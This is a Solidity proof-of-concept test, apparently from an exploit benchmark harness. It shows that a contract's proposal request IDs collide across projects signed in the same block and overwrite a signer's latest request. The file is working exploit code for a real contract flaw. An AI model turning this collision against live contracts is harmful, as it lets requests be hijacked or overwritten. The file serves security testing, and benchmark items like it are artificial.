// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        string memory recParam = "same-rec-param";
        string memory serverURL = "https://app.crestal.network";

        // First proposal request for project 1
        bytes32 d1 = blueprint.getRequestProposalDigest(pid1, recParam, serverURL);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, d1);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(
            pid1, recParam, serverURL, abi.encodePacked(r1, s1, v1)
        );

        // Second proposal request for a DIFFERENT project, same block, same signer, same recParam
        bytes32 d2 = blueprint.getRequestProposalDigest(pid2, recParam, serverURL);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, d2);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(
            pid2, recParam, serverURL, abi.encodePacked(r2, s2, v2)
        );

        // requestID omits projectId and relies on block.timestamp -> collision
        assertEq(req1, req2, "proposal requestIDs should collide across projects in same block");
        assertEq(blueprint.getLatestProposalRequestID(signer), req2, "latest request overwritten");
    }
}
